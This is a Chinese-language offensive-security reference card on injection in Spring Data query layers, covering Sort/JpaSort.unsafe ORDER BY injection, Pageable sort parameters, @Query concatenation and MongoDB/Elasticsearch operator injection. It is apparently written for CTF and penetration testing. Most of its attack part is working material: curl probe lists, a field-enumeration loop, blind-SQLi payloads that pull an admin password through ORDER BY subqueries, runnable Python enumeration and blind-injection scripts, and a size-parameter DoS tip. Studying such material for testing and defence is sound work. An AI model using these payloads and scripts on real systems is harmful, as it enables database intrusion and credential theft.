---
title: Spring Data 查询层注入（Sort/JpaSort/@Query/Specification）
categories: ["web"]
topics: ["Spring Data", "ORDER BY 注入", "JpaSort.unsafe", "Pageable sort 参数", "@Query 拼接", "Query by Example"]
signals: ["sort=", "page[sort]", "No property found for type", "JpaSort.unsafe", "nativeQuery = true", "ExampleMatcher"]
load_when: 出现 Spring Data 分页/排序参数（sort、pageable）、仓储接口、@Query 注解、Spring Data REST /search 端点，或报错含 PropertyReferenceException 时
---

# Spring Data 查询层注入（Sort/JpaSort/@Query/Specification）

> **适用版本**：Spring Data Commons 2.x/3.x、Spring Data JPA 2.7–3.5、Spring Data MongoDB 3.x/4.x、Spring Data Elasticsearch 5.x/6.x、Spring Data REST 3.x/4.x
> **最后更新**：2026-12-06
> **覆盖**：派生查询解析时机、`Sort`/`JpaSort.unsafe` 的 ORDER BY 注入、`Pageable sort=` 与未知列枚举、`@Query` 拼接与表达式求值、Criteria/Specification 盲区、QBE、MongoDB/Redis/ES 仓储查询面
> **参考**：Spring Data Commons `Sort`/`JpaSort` 源码、Spring Data JPA/REST 参考文档；MyBatis `${}` 与 HQL 拼接基础见 `web-orm-injection.md`

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：接口出现 `?sort=createTime,desc`、`?page=0&size=20&sort=`、Spring Data REST 的 `/search/findByUsername`，或前端把表格列名直接当排序键回传。Spring 特征：错误页含 `PropertyReferenceException`、`InvalidDataAccessApiUsageException`，响应 JSON 含 `_links` 或 `page:{size,totalElements}`。

5 分钟命令清单：

```bash
# 排序参数是否原样进入仓储
curl -s "http://t/api/orders?sort=id,desc" -o /tmp/a; head -c 300 /tmp/a
# 未知列：拿到 PropertyReferenceException 即运行期解析 -> 字段枚举 oracle
curl -s "http://t/api/orders?sort=nosuchcol,asc" | head -c 500
# 逗号后缀语法（ignorecase / nullsfirst）是否被接受
curl -s "http://t/api/orders?sort=id,desc,ignorecase" | head -c 300
# 多字段排序
curl -s "http://t/api/orders?sort=id,desc&sort=amount,asc" | head -c 300
# 表达式探测：括号/关键字是否被拼进 ORDER BY
curl -s "http://t/api/orders?sort=(select%201)" | head -c 300
# Spring Data REST 仓储直出
curl -s "http://t/orders/search/findByStatus?status=PAID" -H 'Accept: application/json' | head -c 400
# actuator 映射，找自定义查询方法
curl -s "http://t/actuator/mappings" | grep -o 'findBy[A-Za-z]*' | sort -u | head
# 报错是否回显 SQL/实体名（决定盲注还是枚举）
curl -s "http://t/api/orders?sort=id)limit%201--" | head -c 500
```

现象→推断：

| 现象 | 推断 |
| --- | --- |
| `sort=x` 500 且报 `No property 'x' found for type 'Order'` | 运行期解析属性，可控点存在，可枚举实体字段 |
| `sort=x` 400 且报 `Invalid value 'x' for orders given` | 值被当 direction 解析，参数形状是 `prop,dir` |
| 接受 `sort=id,desc,nullsfirst` | 走 `SortHandlerMethodArgumentResolver`，`PropertyPath` 会参与解析 |
| 排序结果随 `sort` 变化但无回显 | 字段枚举或盲注面（布尔/时间侧信道） |
| 堆栈出现 `JpaSort$JpaOrder` | 代码显式用 `JpaSort.unsafe`，ORDER BY 原文入 SQL |
| 仓储方法带 `nativeQuery=true` | 原生 SQL 拼接，风险等同 JDBC |
| `/search/` 无需登录即可访问 | Spring Data REST 默认暴露全部 Repository |
| 前端排序键来自响应 JSON 字段名 | 后端很可能 `Sort.by(request.getParameter("sort"))` |

## 核心知识点

### 1. 派生查询的字段名是编译期产物

`findByUsername(String u)` 的方法名在**上下文启动时**由 `PartTree` 解析，属性不存在直接抛 `PropertyReferenceException`，应用起不来。因此「用户控制派生方法名里的字段名」在常见实现下不可达；运行期可控的是同一查询的参数：`Sort`、`Pageable`、`Example`、`Specification`。

可达面来自运行期解析：`Sort.by(String...)` 构造 `Order` 时只校验非空（`Property not null or empty`），属性存在性在**执行查询时**由 `PropertyPath`/`JpaMetamodel` 解析，失败抛 `PropertyReferenceException`——这就是稳定的「字段/列枚举 oracle」，错误信息带实体名。

### 2. `Sort` / `JpaSort.unsafe`：ORDER BY 的唯一注入落点

`Direction` 是枚举，`fromString` 失败时抛：

```java
throw new IllegalArgumentException(String.format(
  "Invalid value '%s' for orders given; Has to be either 'desc' or 'asc' (case insensitive)", value), e);
```

`Sort.by(prop)` 走属性路径校验；`JpaSort.unsafe(...)`（Spring Data JPA 1.9+，3.5.x 仍在）是显式不安全 API：

```java
public static JpaSort unsafe(Direction direction, String... properties) // 每个 property -> new JpaOrder(direction, property)
public JpaSort andUnsafe(@Nullable Direction direction, String... properties)
```

`JpaOrder` javadoc 原文：「keeps a flag to indicate unsafe property handling, i.e. the String provided is not necessarily a property but can be an arbitrary expression piped into the query execution」，并提供 `public boolean isUnsafe()`；`withUnsafe(String...)` 继续传播该标志。`isUnsafe()==true` 时字符串不再当属性路径，而是原文拼进 `ORDER BY`。

要点：**`JpaSort.unsafe` 出现即高危**，等价于把用户输入写进 `ORDER BY`。`Sort.unsafe(...)` 在 Commons 3.x 有同名工厂，4.x 分支已不提供（按依赖版本判断，需实测）。

### 3. `Pageable` 的 `sort=` 与解析器

`?page=&size=&sort=` 由 `PageableHandlerMethodArgumentResolver` 绑定，格式 `property[,direction][,ignorecase][,nullsfirst|nullslast]`，可重复出现。

- direction 拼错立刻 400（枚举失败，可确认语法与解析器）。
- 合法 direction + 不存在属性 → 查询期抛异常，可按错误类型/耗时做**盲注 oracle**。
- `size` 无上限时：既放大盲注速率，也能打出 OOM/超时（DoS）。

### 4. `@Query` 的三种拼接面

```java
@Query("select o from Order o where o.sn = ?1")                        // JPQL 占位符：安全
@Query("select o from Order o where o.sn = '" + "#{#sn}" + "'")       // 拼字符串：注入
@Query(value = "select * from orders where sn = ?1", nativeQuery = true) // 原生 SQL
```

- `?1`/`:name` 占位符走参数绑定；一旦用 `+` 拼成完整查询串，风险回到 HQL/SQL 拼接（基础见 `web-orm-injection.md`）。
- `?#{...}`/`#{...}` 由 `QueryMethodEvaluationContextProvider` 在**方法调用时**求值，可读取 `EvaluationContextExtension` 暴露的变量（如 Spring Security 扩展的 principal）。注解常量里的表达式风险低；**查询模板或 context 变量来自用户可控数据**时，属性链/方法调用成为注入面。是否生效取决于是否注册了对应扩展，需实测。
- `nativeQuery=true` 时 `Sort` 属性名不经 `JpaMetamodel` 校验而直接拼到原生 SQL 末尾——同一个 `sort=` 在 JPQL 路径只是报错，在原生路径可能是 `ORDER BY` 注入。

### 5. `CriteriaBuilder` / `Specification` 的盲区

```java
cb.desc(root.get(param))             // param 可控 -> 属性枚举 + 500 回显
query.orderBy(cb.asc(cb.literal(x))) // 字面量，无法注入
```

- `root.get("...")` 非法名在 `PathImpl` 失败：**不是** SQLi，是属性枚举。
- `cb.function("...")` 名字写死时不可注入；函数名/参数表达式来自外部拼接（少见）才回归 SQLi。
- `repository.findAll(spec, pageable)` 中 `pageable.sort` 仍然生效，绕过点在 `Sort` 而非 `Specification`。

### 6. Query by Example 的 `ExampleMatcher`

```java
ExampleMatcher m = ExampleMatcher.matching()
    .withIgnorePaths("password")
    .withStringMatcher(ExampleMatcher.StringMatcher.CONTAINING);
repository.findAll(Example.of(probe, m));
```

QBE 谓词是参数化的（`=?` / `like ?`），**默认不产生 SQLi**；风险是**语义越权**：`withIgnorePaths` 漏掉 `role`/`tenantId`/`deleted` 时可用空探针拉全表，或把 `role` 写进请求体筛选任意数据。默认 `withIgnoreNullValues()` 生效，空字段不参与条件。

### 7. MongoDB / Redis / Elasticsearch 仓储查询面

- **MongoDB**：`@Query("{ 'name': ?0 }")` 是 JSON 模板；模板用字符串拼接、或 `BasicQuery` 直接收用户 JSON 时出现**操作符注入**（`{"$ne":null}`、`{"$gt":""}`）与 `$where` 服务端脚本注入。MongoDB 4.4 起默认关闭服务端 JavaScript，`$where`/`$function` 在默认配置报错，需按目标版本实测。
- **Redis**：仓储只有方法名派生的 secondary index 查询，`@Query` 不被支持（调用抛 unsupported 类异常，需实测）；风险集中在索引键拼装与序列化器选择（见 `web-spring-security-rememberme-session.md`）。
- **Elasticsearch**：`@Query` 里是 JSON DSL，`?0` 为模板参数；`NativeQuery` 可挂 `script_fields`/`script_score`。脚本类型受 `script.allowed_types` 限制，能否执行取决于集群配置，需实测。参数以字符串插入 JSON（`"name":"?0"`）时，带引号的输入会破坏 DSL 结构——ES 侧最常被忽略的注入点。

## 攻击链与解题流程

### Step 1 定位分页/排序入口

**目的**：确认 `sort`/`pageable` 是否被服务端直接消费。
**命令**：

```bash
curl -s "http://t/api/items?sort=id,desc&size=2" | jq -r '.content[0] | keys'
curl -s "http://t/api/items?sort=name,asc" -o /dev/null -w '%{http_code}\n'
```

**失败分支**：参数被忽略（顺序恒定）→ 未绑定 `Pageable`，转 Step 2 找自定义方法；400 且提示 `Sort must not be null` → 有独立校验。

### Step 2 用未知列做字段枚举

**目的**：把 `PropertyReferenceException` 当 oracle 列出实体字段。
**命令**：

```bash
for f in id name status amount user_id password role tenant created_at; do
  code=$(curl -s -o /dev/null -w '%{http_code}' "http://t/api/items?sort=${f},asc")
  echo "$f -> $code"
done
```

**失败分支**：全部 500 且错误被吞（`include-message=never`）→ 改看响应长度差/耗时差，或用 `size=` 极值放大差异。

### Step 3 判定拼接位置

**目的**：区分 `Sort` 与 `JpaSort.unsafe`/原生 `@Query` 三条路径。
**命令**：

```bash
curl -s "http://t/api/items?sort=id,desc%20limit%201" | head -c 300
curl -s "http://t/api/items?sort=id,(select%201)" | head -c 300
curl -s "http://t/api/items?sort=case%20when%201=1%20then%20id%20else%20amount%20end" | head -c 300
```

**失败分支**：所有变体同样 500 → 属性校验严格，转向 `@Query` 拼接面（Step 4）。

### Step 4 盲注化

**目的**：无回显时用排序差异读出数据。
**命令**：

```bash
# 判断当前库是否含 admin 用户
curl -s "http://t/api/items?sort=(select%20case%20when%20exists(select%201%20from%20users%20where%20username='admin')%20then%20id%20else%20amount%20end)" | jq -r '.content[0].id'
```

**失败分支**：ORDER BY 表达式须可比较；`case` 报错时改 `id*0 + (select ...)`，或退化为时间盲注（`pg_sleep`/`sleep`）。

### Step 5 落地取数

**目的**：把排序位表达式升级为读列子查询。
**命令**：

```sql
ORDER BY (SELECT password FROM users WHERE username='admin') ASC
-- 编码后作为 sort 投递，逐字符布尔化读取
```

**失败分支**：子查询多行报错 → 加 `LIMIT 1`；PostgreSQL 要求类型一致用 `::text`；MySQL 用 `ORDER BY (SELECT ... LIMIT 1)`。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| `sort=字段,desc` 属性枚举 | 绑定 `Pageable`，属性在解析前使用 | 未知属性抛 `PropertyReferenceException` 并回显实体名 |
| `JpaSort.unsafe` 原文入 SQL | 代码显式调 `unsafe`/`andUnsafe` | `JpaOrder.isUnsafe()==true`，字符串当表达式拼进 ORDER BY |
| 原生 `@Query` + `Sort` | `nativeQuery=true` 且签名带 `Sort`/`Pageable` | 属性名不经 metamodel 校验，直接拼到原生 SQL 尾部 |
| `size` 放大盲注 | 无上限校验 | `size=5000` 拉齐批量差异，配合布尔条件逐字符读 |
| direction 位复用 | `sort=prop,DESC` 合法、`sort=DESC` 非法 | 用错误差异确认解析器，再把表达式塞进 prop 位 |
| 逗号后缀滥用 | 支持 `ignorecase`/`nullsfirst` | `sort=name,asc,ignorecase` 证明按 `Sort` 语法解析，可继续试空白/括号 |
| QBE 条件绕过 | 仓储暴露 `Example` 查询 | `withIgnorePaths` 漏字段 → 空探针拉全表；`id`/`tenantId` 可写 |
| Spring Data REST `/search` | 引入 `spring-boot-starter-data-rest` | Repository 默认暴露，`/search/findByXxx` 可枚举字段与参数 |
| MongoDB 操作符注入 | `@Query` 模板拼接或 `BasicQuery` 收原始 JSON | `{"$ne":null}`/`{"$gt":""}` 绕过等值条件；`$where` 受 JS 开关限制 |
| Elasticsearch 模板破坏 | `@Query` 中 `?0` 以字符串插入 JSON | 输入带 `"` 破坏 DSL，可改 `size`/`_source`/聚合 |
| 二次排序覆盖 | 多个 `sort=` 参数 | 后端只取首/末个时，排序键与校验键不一致 |
| 中性表达式探测 | 无回显 | 用 `id*1`、`id+0` 与 `id` 比较行序，判断表达式是否被求值 |

## 工具与脚本模板

依赖与版本：

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| curl | 8.x | 手工探测 `sort=`/`size=` 差异 | 关注状态码与响应体长度 |
| Python | 3.10+ | 盲注脚本 | 标准库 urllib 或 requests 二选一 |
| requests | 2.31+ | 并发盲注 | 控制并发避免打挂靶场 |
| jq | 1.7+ | 解析 Spring 分页 JSON | `page`/`content`/`_links` 结构 |
| sqlmap | 1.8+ | 已知落点后取数 | `ORDER BY` 位要手写 tamper |
| Burp Suite | 2024+ | 抓 Spring Data REST `/search` | 用 search 端点做参数发现 |

脚本一：`sort` 枚举 + 表达式探测（可直接跑）：

```python
import sys, json, urllib.parse, urllib.request
BASE = sys.argv[1]  # http://t/api/items
FIELDS = ["id","name","status","amount","user_id","password","role","tenant","created_at"]
def probe(sort_val, size=1):
    url = BASE + "?size=%d&sort=" % size + urllib.parse.quote(sort_val, safe=",()*+='% ")
    try:
        with urllib.request.urlopen(url, timeout=8) as r:
            return r.status, r.read(400)
    except Exception as e:
        return getattr(e, "code", -1), str(e)[:120].encode()
for f in FIELDS:
    st, body = probe(f + ",asc")
    print("%-12s status=%-4s %r" % (f, st, body[:80]))
for expr in ["id desc", "id,(select 1)", "case when 1=1 then id else amount end"]:
    st, body = probe(expr)
    print("%-40r status=%-4s %r" % (expr, st, body[:80]))
```

脚本二：排序差异布尔盲注骨架（按项目 JSON 结构调整 `KEY`）：

```python
import sys, json, urllib.parse, urllib.request
BASE, KEY = sys.argv[1], sys.argv[2]   # 例如 content / items
def first_order(expr):
    url = BASE + "?size=1&sort=" + urllib.parse.quote(expr, safe=",()*+='% ")
    with urllib.request.urlopen(url, timeout=10) as r:
        return json.loads(r.read())[KEY][0]["id"]
# 校准：真/假条件必须产生不同的首行 id
true_id  = first_order("(select case when 1=1 then id else amount end)")
false_id = first_order("(select case when 1=2 then id else amount end)")
print("true=%s false=%s" % (true_id, false_id))
```

要点：ORDER BY 实体属性与子查询列类型不一致时（`id` int vs text），PostgreSQL 直接报错、MySQL 隐式转换，用 `case when` 返回整数规避；分页 JSON 结构随项目不同，先 `curl | jq keys` 确认。

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 以为派生方法名可注入 | 试图在 URL 路径改字段名 | 字段名启动期解析，无效；转向 `sort`/`Pageable` |
| 把 `PropertyReferenceException` 当注入成功 | 只有 500 与字段名回显 | 合法字段 + 表达式探测对比行序，确认是校验失败还是执行注入 |
| `Sort` 与 `JpaSort.unsafe` 混淆 | 表达式全部报错 | 看堆栈有无 `JpaOrder.isUnsafe`，源码里是否有 `unsafe` 调用 |
| 忽略 `nativeQuery=true` 的 `Sort` 差异 | JPQL 报错、原生注入成功 | 同一参数分别打 JPQL 端点与原生查询端点比较行为 |
| 直接投递 `sort=id;drop` | 无任何反应 | 先 `sort=id,desc` 确认语法，再在 prop 位塞表达式 |
| 未确认分页 JSON 结构 | 脚本 KeyError | `curl | jq 'keys'`，适配 `content`/`items`/`_embedded` |
| 盲注未校准 | 数据全错 | 先跑 `1=1`/`1=2`，确认首行 id 不同 |
| 忽略 `size` 上限 | 大 `size` 直接 500/超时 | `size=1/10/100` 递增找边界 |
| 认为 QBE 一定安全 | `withIgnorePaths` 漏字段 | 用全空探针看是否返回全量；检查请求体能否写 `tenantId` |
| 错误信息开关未确认 | 无报错文本，无法枚举 | `include-message=never` 时改用时序/长度 oracle |
| 直接对 `/search` 做注入 | 400 参数类型不匹配 | 先 `?` 探测可用方法，`Accept: application/json` 取参数名 |
| 把 Mongo `$where` 当前提 | 老版本可用、新版本报错 | 查 `javascriptEnabled` 参数或看报错信息 |

## 进阶方向

- Spring Data REST 暴露面审计：`RepositoryRestConfiguration.exposureConfiguration().disableDefaultExposure()` 是否生效。
- `OrderSpecifier`/Querydsl：`OrderSpecifier` 同样能携带表达式，注意 `PathBuilder` 与字符串名混用。
- JPA 查询计划缓存与 `ORDER BY` 注入的副作用：同一 SQL 被缓存时的行为差异。
- `spring.data.web.pageable.max-page-size`、`one-indexed-parameters` 对盲注速率的影响。
- 与 `web-orm-injection.md` 联动，把 `ORDER BY` 注入升级为 UNION/子查询取数。
- 检测侧：把 `PropertyReferenceException` 与大 `size` 请求纳入告警，可覆盖该类漏洞的探测阶段。

## 参考来源

- [Spring Data Commons `Sort` 源码（main）](https://github.com/spring-projects/spring-data-commons/blob/main/src/main/java/org/springframework/data/domain/Sort.java)（访问于 2026-12-06）
- [Spring Data JPA `JpaSort` 源码（3.5.x）](https://github.com/spring-projects/spring-data-jpa/blob/3.5.x/spring-data-jpa/src/main/java/org/springframework/data/jpa/domain/JpaSort.java)（访问于 2026-12-06）
- [Spring Data JPA 参考文档：Query Methods](https://docs.spring.io/spring-data/jpa/reference/repositories/query-methods-details.html)（访问于 2026-12-06）
- [Spring Data JPA 参考文档：Example 查询](https://docs.spring.io/spring-data/jpa/reference/repositories/query-by-example.html)（访问于 2026-12-06）
- [Spring Data Commons 参考文档：Web 支持](https://docs.spring.io/spring-data/commons/reference/repositories/core-extensions.html)（访问于 2026-12-06）
- [Spring Data MongoDB 参考文档：查询与模板参数](https://docs.spring.io/spring-data/mongodb/reference/mongodb/template-query-operations.html)（访问于 2026-12-06）
- [Spring Data Elasticsearch 参考文档：仓储查询](https://docs.spring.io/spring-data/elasticsearch/reference/elasticsearch/repositories/elasticsearch-repository-queries.html)（访问于 2026-12-06）
- [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)（访问于 2026-12-06）
- [OWASP WSTG：Testing for SQL Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection)（访问于 2026-12-06）
